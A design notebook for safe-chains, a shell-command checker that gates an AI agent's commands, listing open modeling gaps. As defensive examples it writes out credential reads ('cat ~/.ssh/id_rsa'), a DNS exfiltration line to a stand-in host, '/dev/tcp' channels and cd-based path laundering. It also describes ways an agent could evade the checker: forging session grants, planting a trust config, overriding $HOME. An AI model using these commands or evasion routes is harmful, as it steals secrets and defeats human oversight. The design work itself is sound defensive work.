# Hard Problems & Open Interactions — a running log

**Living document.** Problems the behavioral capability model
(`behavioral-taxonomy-v1.4.md`) does not yet capture — cross-command
interactions, runtime-dependent facts, and modeling gaps we've noticed but not
resolved. This is a *notebook*, not a spec: entries are here to be remembered and
returned to, not because we have answers. Add freely; promote to a spec section
only when an entry is actually solved.

Each entry: the problem, why the per-command profile misses it, and any leads.
Status ∈ `open` · `partial` (some design exists) · `parked` (deferred by choice).

---

## Modeling gaps

### HP-1 · Contained vs. unattended are two axes, not one — `status: resolved`
The `ci` level fused two independent ideas: **unattended** (no human to catch a
bad dependency → *tighten* provenance: pinned, no `curl|sh`) and **contained** (a
sandbox bounds blast radius → *relax* reach). They pull in opposite directions and
have no reason to travel together.
**Resolved** (`behavioral-taxonomy-refinements` §5): the two axes separate cleanly — and
**both are modifiers, not levels**. **contained** becomes the isolation *modifier*
(HP-2); **unattended** was first modeled as a stricter `ci` *level*, but that level would
never be selected in a human-in-the-loop hook, so it is **retired** — its one durable
idea (tighter provenance) becomes the opt-in **`pinned-provenance`** modifier. Neither is
a tier; both transform the profile the active level judges.

### HP-2 · Is containment a level or a modifier? — `status: resolved`
A confirmed sandbox shifts the admissible region of *whatever level you're in*
(isolation clamps locus → `sandbox-scope`, v1.1 §3.2). That is the behavior of a
**modifier** applied to a profile, not a distinct level.
**Resolved** (`…-refinements` §5): **modifier.** A sandbox transforms the profile
(clamp `locus` to `sandbox-scope`, cap `reversibility` to `recoverable`, re-add
breach loci) *before* the level predicate runs — which is exactly the existing §3.2
isolation mechanism. So containment is subsumed by §3.2 and composes with every level
for free; `contained-mode` is retired as a level. The "isolation credit" (does this
level trust this sandbox kind?) stays on the level side and does not entangle the
transform — the modifier only ever *reduces* the profile, so a level can always
choose to still deny.

### HP-3 · Cross-command / cross-session flow — the statelessness wall — `status: partial`
The per-command profile cannot see that command **A** wrote a script and command
**B** executes it, or that **A** fetched a secret into a file and **B** uploads it.
Within one shell line the CST exposes the data edges; *across* lines and across
sessions there is no shared state. This is the hardest structural problem.
*Lead:* session-taint — an externalized, hook-written `{path → label}` store
(v1.1 §3.4, annex `flow-engine` §B). Resolves within-session confidentiality;
gives **no** guarantee across unobserved copies or separate sessions. Prevention
stays only for integrity flows, which are intra-line-visible.

### HP-4 · Environment mutation that reinterprets later commands — `status: open`
`export PATH=…`, `git config core.pager`, writing `.envrc`, `alias`, activating a
venv: the danger is entirely in how they change the *meaning of future commands*
(now `python` resolves to a different binary), which the mutating command's own
profile cannot express as a concrete effect. `persistence = reconfiguring` flags
*that* it happened; the downstream reinterpretation is unmodeled.
*Lead:* treat reconfiguring writes as integrity events on the environment itself
(a sink), so a later `execute` reading a poisoned PATH is a low-integrity flow —
but this needs the session state of HP-3 to connect the two.

### HP-5 · Path shape ≠ resolved target (symlink / TOCTOU) — `status: partial`
Facets like Locus are inferred from the *argument string* (`classify_locus`), but
a worktree-local path can be a symlink to `/etc`, or be swapped between check and
use. The string says `worktree`; the resolved target is `machine`. We cannot
resolve safely at check time (resolving may itself have effects; the FS can change
after).
*Lead:* worst-case any path whose target isn't statically pinnable — but that is
coarse and may over-deny common safe cases. No clean answer yet.
*Accepted (glob listing):* a glob that starts with a pattern character could match a file named
like a flag (`-delete`), so it is unknown unless the hook knows the working directory. When it does,
the folder is listed at decision time and the matches classify as the words the command receives,
provided none begins with `-` or holds a newline. A file created between the decision and the shell
expanding the glob is not seen; that window is accepted, except where the pattern could name a
protected path (`.git`, `.envrc`, a hooks config): the line is then also judged on the pattern as
typed, so a write asks whether or not the name is there yet. Shell options that change matching
(`dotglob`, `nocaseglob`, `GLOBIGNORE`, `nullglob`) set earlier in the session are not seen either:
bash's defaults are assumed (`src/cst/opaque/glob.rs`).
*Accepted (links on disk):* when the hook knows the working directory and root, a path is followed
through every symbolic link that exists at decision time before it is placed (`src/pathctx/place/physical.rs`):
each component is looked up with `lstat`, a link is replaced by its target relative to the link's
folder, `..` steps back from the physical place, and the project root is resolved the same way. A
read or write follows the last component; a rebind (`rm`, `mv`, `ln`) keeps it unless the path ends
in `/`. A component that does not exist yet is kept as written, since nothing below it can be a link.
A path part holding `*`, `?` or `[` is read both as a plain name and as a pattern over its folder,
wherever the path came from. A loop, more than 40 links, an unreadable link, a folder that cannot be
listed, or readings that lead to different places (or through different links) when any goes through
one is unpinnable and worst-cased. Limits: the lookup happens when the hook
decides, not when the shell runs, so a link created or swapped in between is not seen. An earlier
command in the same line cannot write a new one out of the project, because `ln -s` to a target
outside the project is gated (below). It can still copy or move a link that already exists under a
new name (`cp -R`, `rsync -a`, `mv`), and a later command in the line is judged on the name as it
stood at decision time. Another process racing the decision can do the same, and no check made
before execution can close that. Hard links are not seen. A command that acts on a link named as
its operand (`cp -R`, `rsync -a`, `chmod -h`, `chflags -h`, `tar -c`) is judged at the link, not
where it leads, unless a flag makes it follow (`-L`, `-H`, `--dereference`, `rsync -k`).
*Accepted (recursive reach):* a recursive write names one folder and writes everything below it, so
`chmod -R 755 .` reaches `.git/hooks`. The tree below a recursive operand (and below a tree copy's
source, for `cp -r`, `rsync`, `ditto`) is listed at decision time, without following links, for a
write-frozen name; the command is judged as writing the first one found. `find`, and `fd` when it
lists hidden entries, stand for an item inside it. A tree past 20,000 entries is judged as reaching
one by a write, but not by a removal, which plants nothing, or a read (`src/engine/resolve/frozen_reach.rs`). Same race as
above. A walk that follows links (`find -L`, `fd -L`, `cp -RL`, `rsync -L`) enters links to folders
inside the project and is judged on each link that leads out of the tree, as a write or read inside
where it leads (`src/engine/resolve/frozen_walk.rs`); `rsync -K` is judged through the links to
folders already in its destination. `find`'s own filters narrow the walk only in shapes whose
meaning is certain: a leading `-path ./.git -prune -o`, and `-not -path`/`-type f` filters ANDed
before the first action (`src/handlers/coreutils/find_skip.rs`). A positive `-name` filter does not,
since the files inside `.git` have names nobody chose. Items that `echo`, `printf` or `ls -d` hand to
`xargs` are judged at the worst blank-separated piece by where it may be written as well as read
(`src/cst/echoed.rs`), and a custom `xargs -d` delimiter makes them unknown. Not covered: `pax`,
`cpio`, `xar` and `aa` extraction writing a `.git` member, and readers that follow links inside a
tree by default or by flag (`zip -r`, `rg -L`, `grep -R`), which read where the links lead; reads
inside the project are allowed anyway, and a link out of it is a committed link (the hostile
checkout this tool does not defend against).
*Partial (creation-time):* when a link is *created* (`ln [-s] TARGET LINK`), the target
is **explicit on the command line**, not something we'd have to resolve — so the `ln`
resolver gates the target on its own locus (`observes`), closing the in-session
"`ln` as a `cp`-bypass" hole (`ln ~/.ssh/id_rsa ./x` denies like `cp`). This does *not*
touch the race above: a link created *outside* our observation after the decision is not
seen. A link that already exists is followed (above).

### HP-6 · Indirection: safe-looking names that run project code — `status: partial`
`./gradlew`, `./mvnw`, `npm run x`, a shell function or alias shadowing a real
command, a wrapper script in the worktree. The *name* looks benign; the *behavior*
is arbitrary project-controlled code (`ambient-config` execution provenance).
*Lead:* the task-runner delegation frame marks these opaque → worst-case (v1.1
§3.1). Covers the named cases; a locally-defined function/alias shadowing a
trusted name is not yet detected.

### HP-7 · Interpreter payloads are opaque — `status: parked`
`python -c`, `psql -c`, `awk`/`jq` programs, `perl -e`: the risk lives inside a
string in a foreign language. We treat the payload as opaque worst-case, which
denies a great deal of legitimately-safe usage.
*Lead:* per-language sub-models (a mini-analysis per interpreter). Parked —
expensive and each language is its own project. Opaque-by-default until then.

### HP-8 · Reversibility & scale depend on unseen runtime state — `status: open`
`rm file` is `recoverable` inside a git repo and `irreversible` outside it;
`git reset --hard` depends on whether work was committed; `rm -rf *` depends on
cwd; `find . -delete` depends on where `.` is. The profile can't know repo state
or cwd contents, so it must assume worst-case — sometimes over-denying, sometimes
(if we assume best-case) under-denying.
*Lead:* none clean. Possibly a per-level policy on how to resolve the unknown
(strict levels assume irreversible; `developer` may assume repo-recoverable).

### HP-9 · A "read" can be the exfiltration — `status: partial`
`cat ~/.ssh/id_rsa` is `operation = observe`, yet printing to stdout *is* the leak,
because the reader (model/provider) is an untrusted sink. Operation-severity and
disclosure-audience are separate facets that jointly constitute the risk.
*Lead:* the confidentiality-flow doctrine — detect + elevate `secret → disclosure`
(v1.1 §3.4). Handled within a line; the "is the model a trusted sink?" question is
a policy the level must state, not a fact the command carries.

### HP-10 · Composition beyond per-segment checks — `status: open`
Chain segmentation classifies each segment of `a && b | c` independently, and the
allowlist floor makes that sound for *admission*. But flows and ordering cross the
operators: `b` may depend on a side effect of `a`; a pipe carries data the two
endpoints' profiles don't individually reveal. Within one line the flow pass sees
the pipe; across `&&`/`;` statements it does not (that's HP-3 again, at statement
granularity).
*Lead:* extend the flow graph across `;`/`&&` within a single invocation (cheap —
same CST); across invocations remains HP-3.

### HP-11 · Content-derived write locus — `status: open`
`tar x`, `unzip`, and templating tools write to paths embedded in the *data they
consume* (`../../etc/cron.d/x` inside an archive — zip-slip), not on the command
line. Locus becomes a function of attacker-influenceable content, unknowable at
check time. A cousin of HP-5 (path-shape ≠ resolved target), but driven by file or
stdin *content* rather than a symlink. Surfaced by pilot-2 #21.
*Lead:* worst-case any extraction of an untrusted archive to `locus=machine`;
per-tool mitigations (`--one-top-level`, `tar --keep-old-files`, `unzip -d` + path
audit) exist but are not checkable from the command shape.

### HP-12 · Ambient-state target locus — `status: open`
For every remote / payload-frame command (`kubectl apply`, `aws …`, `psql`,
`gh api`), *which* remote is hit — dev cluster or prod, throwaway account or the
billing one — is set by **session state**: the kubeconfig context, `AWS_PROFILE`,
`$KUBECONFIG`, `gcloud config`, `$DATABASE_URL`. Not the command line. So the
dominant facet (locus = which remote, and thus the blast radius) is invisible to
the checker: `kubectl apply -f x.yaml` is harmless against kind and catastrophic
against prod, same bytes. Generalizes HP-4 to blast radius; see
`behavioral-taxonomy-payload-frame` §4.2.
*Lead:* reading the ambient target (kubeconfig/env) is itself fraught — it can
change after the read (TOCTOU) and reading may have cost. Possibly a level-side
policy: strict levels refuse payload/remote commands whose target isn't pinned
*on the command line* (`--context`, `--profile`, explicit host). **Concretized**
(`behavioral-taxonomy-refinements` §3, R26): the `infra` level admits remote
mutation only when `locus.remote = pinned` — an ambient target resolves to
worst-case and prompts. This is a mitigation, not a closure: it moves the risk
from silent to explicit, not away.

### HP-13 · Channel completeness — `status: open`
Disclosure / Secret / Network enumerate file + stdout + known-network
sinks/sources, but real data channels also include the **clipboard**
(`pbcopy`/`pbpaste`), **`/dev/tcp`** redirects, **DNS labels** (`dig
$(secret).evil`), the **keychain**/credential stores, and **another process's
memory or argv** (`lldb -p`, `ps aux`). The set is open-ended, and the covert
network forms (`/dev/tcp`, DNS) defeat any detection that keys "network" on known
binaries. Surfaced by pilot-3 §B/§D.
*Lead:* enumerate a channel taxonomy (fs / stdout-to-model / network /
clipboard / IPC / credential-store / cross-process); treat unknown channels as
worst-case. Whether the list can ever be *closed* is the open question.

### HP-14 · Deferred, triggered, and interactive execution — `status: open`
The profile describes a *present* effect, but execution can be decoupled from the
check: **scheduled** (`cron`, `at`), **event-triggered** (`watchexec`, `entr`),
**detached-persistent** (`nohup`, `setsid`), or **interactive** (`ssh` with no
command, a REPL, `vim :!`, `docker run -it`) where the payload is *future input*
unavailable at check time. "Will run arbitrary code at 3am / on every save / after
I log out / whenever I type it" is a temporal shape the model has no vocabulary
for. Surfaced by pilot-3 §A.
*Lead:* a **trigger** sub-axis of persistence (`immediate | scheduled | event |
boot | detached`) plus an **interactive frame** whose nested payload is opaque and
unbounded → worst-case for the granted context.

### HP-15 · Content-to-model exposure: locus + audience, never a secret detector — `status: partial`
Reframed 2026-07-08 by the fail-closed principle (`…-engine` §0). safe-chains does
**not** detect secret files — that is a denylist (unlisted = safe by omission). The work
a detector would have done is carried by two fail-closed facets: **`locus`**
(`classify_locus` — worktree content trusted, home/absolute not, unpinnable → worst) and
**`disclosure.audience`** (the flow analysis reads off the command shape whether content
goes to the model or into a pipe/redirect/`$()` consumer). `cat ~/.ssh/id_rsa` is denied
because it is a `user`-scope content read to the model — which also catches the
unanticipated `cat ~/.config/newtool/token` — while `tool --password-stdin < secret` /
`export K=$(cat secret)` feed a *consumer* (`audience ≠ content-to-model`) and stay
allowlist-able. The `secret` facet is reserved for commands that *positively* extract
credentials (keychain, `gpg -d`). *Lead:* wire level clauses to gate on `locus` +
`disclosure.audience`; the flow pass supplies the audience. Design clear; needs the
disclosure classifier + the flow pass.

### HP-16 · The binary basis over-denies "usually safe" reads — `status: proposed`
§0's fail-closed rule has two states — `structural` (proven → auto) and `worst-case`
(unresolved → ask) — and shoves "safe in the normal case but not provably always" into
the second. `ps aux` is the exemplar: cross-principal argv is secret-free ~99.9% of the
time but can carry a password (the argv-secret anti-pattern). *Proposal* (`…-engine`
§0.1): a third **`attested`** basis — a positively-researched typicality with a *named*
residual — and a per-level **residual tolerance** deciding whether `attested` auto-runs.
Keeps it allowlist-honest (positive claim, named residual, absence → worst-case) and
separates *attesting* a typicality from *auto-approving* on it. Reputation-adjacent
(`delegation` B.5); rides beside the facets, not inside a facet ordinal. Open: per-claim
vs per-capability; residual representation; whether any default level accepts `attested`.

### HP-17 · Session-scoped human grants must be unforgeable by the agent — `status: proposed`
A user wants to allow a normally-not-allowed command *for the current session only*
(approve `terraform apply` once, forget it when the session ends). Storing the allowance
is trivial; the hard part is that it must be writable **only through a channel the agent
cannot drive.** Every agent-writable store — a file, a cwd config, an env var the agent
sets — is forgeable: the agent just writes the allowance and runs the command. This is
the *same* threat as an agent dropping `.safe-chains.toml` to escalate its own trust; a
session-allow file is that hole again. Only two channels are unforgeable: (1) the
**harness's own human-approval memory** — a keypress the agent can't synthesize — reached
only if safe-chains **abstains** rather than returns `allow` (an `allow` *suppresses* the
prompt, so no approval can be remembered); and (2) a **separate human TTY/UI** the agent
lacks (the `!` REPL prefix, a menu-bar app). *Key realization:* the harness already gives
unforgeable **scoping** for free (the `session_id` in the hook payload) and unforgeable
**write-auth** for free (approve-and-remember), so the feature is really the
**deny-vs-abstain distinction**, not a new store — abstain on "above-level but not
catastrophic," let the harness own session memory. Modeled cleanly, a session grant is a
temporary extra allow-clause unioned onto the active level, keyed by `session_id`, and
expressed as a capability **profile, not a raw string** (a string is gamed by a
semantically-equal variant; a loose pattern over-grants). *Lead:* don't build an internal
store; lean on the harness. If safe-chains must own it, a local daemon keyed by
`session_id`, written only via an out-of-band human UI. Connects to HP-3 (statelessness)
and HP-4. *Broader lead:* pursue **deeper harness integrations** to prototype the
abstain→remember loop and a first-class session-grant channel — an easily-configurable
harness like **`pi`** is a strong candidate to build this against.

### HP-18 · Capability laundering — equivalent commands must gate equivalently — `status: guarded`
Each command is resolved independently, but many reach the *same* capability by different
means: `cp ~/.ssh/id_rsa ./x`, `ln ~/.ssh/id_rsa ./x` (alias), `install`, `dd if= of=`,
`rsync`, `tar cf ./x ~/.ssh` all bridge a home file's content into the tree. If one
resolver under-gates an operand, it becomes a *bypass* of the others. The root cause is
that a command's safety-relevant effect (which locus it reaches) can diverge from its
surface verb — `ln` "creates a link," but the effect is a read-bridge to the target
(caught in the `ln` resolver; annex `…-engine`). The general discipline: **every operand a
command touches must contribute a capability at that operand's locus** — no operand
silently dropped.
*What a test must assert:* the STRICT property, not monotonicity. Locus-monotonicity ("a
more-sensitive operand never loosens the verdict") does NOT catch an *ignored* operand,
because ignoring leaves the verdict unchanged, and unchanged is "not looser". The guard
must *force* denial: a hot path (`/etc/shadow`, `~/.ssh`, `$VAR`, `..`-escape) in any
touched-path role must deny.
*Leads, weakest→strongest:*
1. **Family differential (shipped):** `transfer_commands_gate_both_operand_roles` sweeps a
   `TRANSFER_CMDS` list × hot paths × {source, dest}. Adding `install`/`dd`/`rsync` = adding
   to the list; a forgotten role fails loudly. Manual list; can't derive `ln ≡ cp`.
2. **Structural — make it unrepresentable:** a shared `transfer_profile(sources, dest,
   per_source, per_dest)` builder that every dual-operand resolver funnels through (they
   already share `sources_and_dest` for *parsing*; share the *assembly* too). Every source
   maps through `per_source`, the dest through `per_dest`, by construction — the hand-written
   caps loop that dropped `ln`'s target can't recur. Backstop the irregular cases with (1).
3. **Operand-role annotation + corpus sweep (shipped):**
   `every_touched_path_operand_is_gated` asserts the *conservation law* — a hot path in any
   touched-path slot forces denial — across **every** resolver, catching a future single-file
   reader that forgets its `observe`, not just transfers. The per-command slot knowledge
   (which positionals are touched paths vs `grep`'s pattern / `head`'s count) is an
   `Operands` contract declared **beside each resolver** in the `RESOLVERS` dispatch table;
   the sweep derives its probes from it — one source of truth. Completeness is now
   type-enforced: `Operands` is a required field of every `RESOLVERS` entry, so a resolver
   *cannot* be added without declaring its contract, and the sweep then covers it
   automatically. *Remaining polish (with the TOML-profile migration):* express that same
   contract in TOML (alongside `positional_shape`) so declarative and Rust resolvers share
   one schema.

### HP-19 · The classifier is blind to the real cwd — `status: resolved (with residuals)`
**Resolved.** A relative path now resolves against the harness cwd/root before
classification, via a scoped ambient context (`src/pathctx.rs`), read as a one-liner by
both legacy `is_safe_write_target` and engine `classify_locus`. Cross-invocation is closed
(harness `cwd`/`root` threaded through `command_verdict_in` / the hook); intra-line
`cd /etc && …` is closed by cwd tracking across chain statements in `script_verdict`.
Per-harness roots wired (env `*_PROJECT_DIR` for claude/gemini/droid/qwen; cursor
`workspace_roots`); the standalone CLI takes `--cwd`/`--root`. **Residuals:** codex/copilot
supply no distinct root and opencode no cwd → those fall back to relative-is-worktree (the
loophole persists there until they gain a root — see HARNESS-BEHAVIORS.md); an unpinnable
`cd` (`~`/`$VAR`/bare) leaves the running cwd unchanged (fail-open); and the env-var roots
are documented-but-unverified until the owed e2e harness tests run. Original analysis below.

### HP-19 (analysis) · The classifier was blind to the real cwd
A relative path is scored **worktree-local unconditionally** — `classify_locus` (and
legacy's `is_safe_write_target`) never consult the actual working directory. So an agent
that `cd`s out of the project launders past the locus gate: `cd /etc && echo x > ./x`
writes `/etc/x`, which a direct `> /etc/x` denies. Proven at both layers by
`gap_cwd_blind_classifier_…` (engine) and `gap_the_verdict_discards_the_harness_cwd` /
`gap_intra_line_cd_…` (production). **This is NOT an accepted residual** — earlier notes
that implied so were wrong. It is closeable; two independent halves:
1. **Cross-invocation / persistent-shell** (agent `cd`'d in a prior turn; the hook fires
   for a later command with `cwd = /etc`). The harness already sends `cwd` in the payload
   and we parse it into `HookInput.cwd` — but `main.rs` computes
   `command_verdict(&input.command)` and drops it. *Fix:* thread `cwd` into the classifier.
2. **Intra-line** (`cd /etc && …` in one command). The payload `cwd` is the *pre-command*
   directory, so it can't help; needs the CST to track `cd` across `&&`/`;` and reclassify
   later relative operands. Independent of (1).
*The load-bearing prerequisite for (1):* resolving `cwd + relative` only distinguishes
"in the project" from "in `/etc`" if we know the **project root** — and safe-chains is a
static string classifier that must **not** touch the filesystem (no `git rev-parse`), so
the root must arrive as **input**, at *runtime*, per session. The chosen source is the
**harness at runtime** (`CLAUDE_PROJECT_DIR` env for claude, `GEMINI_PROJECT_DIR` /
`FACTORY_PROJECT_DIR` / `QWEN_PROJECT_DIR` for gemini/droid/qwen, cursor `workspace_roots`
in the payload) — these are set per session and so work for a **global install** (the
common case: one hook in `~/.claude/settings.json` serving every project). An
install-time-recorded root is a dead end for exactly that reason — a global hook has no one
project — so it is not pursued; a derived root violates §0.2. When the harness supplies no
root (codex/copilot) or no cwd (opencode), fall back to today's relative-is-worktree
assumption; closing the loophole there needs those harnesses to add a runtime root.

### HP-20 · A positive path-admissibility model, finer than the locus ladder — `status: resolved (2026-07-11)`
Shadow validation surfaced this: the engine denies `cat /etc/hosts` (machine locus →
above read-local) the same way it denies `cat /etc/shadow`, because the locus ladder
(worktree / user / machine / …) is coarse and lumps every `/etc/*` file together. That is
correct fail-closed behavior, but it over-denies benign system reads the current allowlist
permits — the headline cost of ever making the engine authoritative.
*The wrong fix:* a hand-picked list of "safe" paths (`/etc/hosts`, `/etc/os-release`, …).
That is a denylist's evil twin and rots the same way the command allowlist would if it were
an ad-hoc list.
*The right shape (the insight):* treat **paths like commands** — a positive, structured
classifier over path segments, where the *level* draws the line, so a stricter level admits
fewer paths than a looser one (exactly as it already admits fewer *loci*). Concretely: refine
the `machine` rung into positively-recognized sub-classes (a read-only system-config file vs
a credential store vs a device), each admitted at the level that warrants it — the same
"positive assertion per facet, unrecognized → worst term" discipline (§0) applied to path
shape instead of command name. Relates to HP-16 (an `attested` "usually-safe" read is the
epistemic version of the same problem: `cat /etc/hosts` is benign ~always but not provably).
*Big task; deliberately not now.* Recorded so the "authoritative engine" decision has the
tightening cost, and its principled fix, on the table.

**Resolved (2026-07-11), the way the note predicted.** `regions/default.toml` is the positive,
structured path classifier — the read/write analogue of the command allowlist. Path shapes map
to ROLES (`public-config`, `kernel-info`, `credential-store`, `device`, …); each role projects
to the `LocalLocus` ladder through a **read face** and a **write face**, so `/etc/hosts` reads
at read-local while its write stays at `machine` (denied). Matching is most-specific-wins,
OS-scoped, fail-closed to `unknown` (deny). The old hand-coded `locus.rs` prefixes
(devices/temp/trusted/home) folded into the data. Levels were untouched — the whole model plugs
in at the capability-builder seam (`read_locus`/`write_locus`). `reads_secret`, persistence for
system-config writes, and a `trigger-surface` role are modeled in the region table and left as
sequenced enrichments. Ships with the engine's go-live as the default.

### HP-21 · The trust root sits in an agent-writable location — `status: partial`
safe-chains reads its grants (and the repo-pinning `[[trusted]]` list) from
`~/.config/safe-chains.toml`, and trusts that file *completely* — a grant there can open
read/write anywhere. But nothing makes the file itself unwritable by the agent: it lives in an
ordinary home path, no harness "blesses" a protected third-party config location (yet), and the
write-block we apply is best-effort (a command-string classifier can't stop a `python`/editor
write). If the agent can influence **what file gets loaded as the trust root**, every guarantee
is theater — it just plants a "grant everything" config and runs. This is the same shape as an
agent dropping a `.safe-chains.toml` to escalate its own trust (HP-17's forgeability problem) —
a self-escalation of the config that governs the checker.
*Attack surface narrowed (2026-07-12):* removed `XDG_CONFIG_HOME` support — the config is now read
**only** from `~/.config/safe-chains.toml`. `XDG_CONFIG_HOME` is an agent-mutable env var, so
honoring it meant an agent could point the trust root at a writable dir (e.g. scratch), plant a
config there (a scratch write self-approves), and have safe-chains load it as fully trusted. The
exploit was **latent for Claude Code** (its hook runs in the harness's process env, not the
agent's mutable shell env, so `export XDG_CONFIG_HOME` never reaches the hook) — but we **must
not depend on being run only in Claude Code**; other harnesses may pass the agent's environment
to the hook, making it live. Dropping XDG is a cheap, self-contained closure of that vector, and
losing user-selectable config locations is a common, acceptable stance for a security-sensitive
CLI. *`HOME` is the same lever, deferred by decision (2026-07-12):* the config location is still
derived from `$HOME` (`~/.config/safe-chains.toml`), and `$HOME` is itself an agent-mutable env
var — a strictly MORE powerful one than XDG (a fake `$HOME` with a "grant everything" config loads
as fully trusted; verified `HOME=$FAKE safe-chains "echo x > /etc/foo"` → ALLOW). The XDG-removal
rationale applies to it verbatim. **Decision: do NOT switch to `getpwuid(getuid())` now.** Reasons:
(1) `$HOME` is set by the OS login path (`login`/`sshd`/`launchd`+PAM) from the same user database
`getpwuid` reads, so in the normal case they're identical — the "fix" re-derives the same value;
(2) unlike XDG (a gratuitous, usually-unset extra lever), `$HOME` is the unavoidable Unix
mechanism, and overriding it would BREAK legitimate custom-`$HOME` setups (containers, CI,
multi-account, dotfile managers); (3) the exposure is the same latent "harness forwards
agent-controlled env to the hook" case no current target does — and a harness that did has already
handed over the keys, so `getpwuid` wouldn't save it. Tracked as a residual, not a fix. *Still open
(the real fix):* a **protected config location** a harness guarantees the agent cannot write, or
integrity-verifying the config the way repo `.safe-chains.toml` is SHA-pinned. Until one exists,
the trust root remains best-effort protected. Connects to HP-17 (unforgeable human grants) and the
config-write abstain decision.

---

## Parked policy decisions

Real choices about level contents (`behavioral-taxonomy-levels.md` §6). Several are
now **decided** in the golden-set (§5):

- **Floating versions in `developer`** → REVISED (2026-07-09): `developer`'s install
  clause now requires **pinned** (`≥ hash-verified`), so floating `npm install left-pad`
  asks. Tighter than the earlier "auto-run floating" call — a deliberate nudge toward
  reproducible installs. (Supersedes the `pinned-provenance`-as-opt-in framing for the
  default level; the clause lands with the npm/cargo resolvers.)
- **Bounded destroy** → DECIDED & SHIPPED: `rm ./file` and `rm -rf ./dir` auto-run within
  the worktree at `developer`; `write-local` doesn't auto-delete. (Destroy carve-in
  authored in `levels/default.toml`.)
- **Exec-surface in `developer`** → REVISED (2026-07-09): `developer` requires install
  **scripts disabled** (`exec-surface = none`, e.g. `npm install --ignore-scripts`), so a
  lifecycle-script install asks. Reverses the earlier "install-hook is inside developer"
  call; same reproducible-installs rationale.

Still open:
- **Per-ecosystem "pinned" test** → DECIDED (annex `delegation` B.6): the
  `floating < version < hash-verified` ladder mapped to concrete command forms for
  npm / pip / cargo / go / apt. `developer` has no pinning floor; the
  `pinned-provenance` modifier requires `≥ hash-verified` (`apt`: `≥ version`, signed).
  Remaining is *implementing* the modifier, not defining it.
- **`git push` auto-run** → DEFERRED as a configurable point of variance (golden-set
  §5.4): teams and individuals disagree; likely a per-user / per-repo setting, not one
  fixed answer.

---

## Solved → promoted (keep the trail)
- **Delegation recursion depth** → not a real problem; compounding is chain
  segmentation + the Scale facet, not a recursion bound (v1.1 §3.1).
- **Level definitions look arbitrary** → the TOML clause model + facet-monotonicity
  proptest makes "never arbitrary" enforceable (v1.1 §4.1–4.2).
- **HP-1 contained-vs-unattended** → two axes separated, both modifiers: contained →
  isolation modifier, unattended → the `pinned-provenance` modifier (`ci` level retired,
  `…-refinements` §5).
- **HP-2 containment level-or-modifier** → modifier; subsumed by §3.2 isolation,
  `contained-mode` retired as a level (`…-refinements` §5).
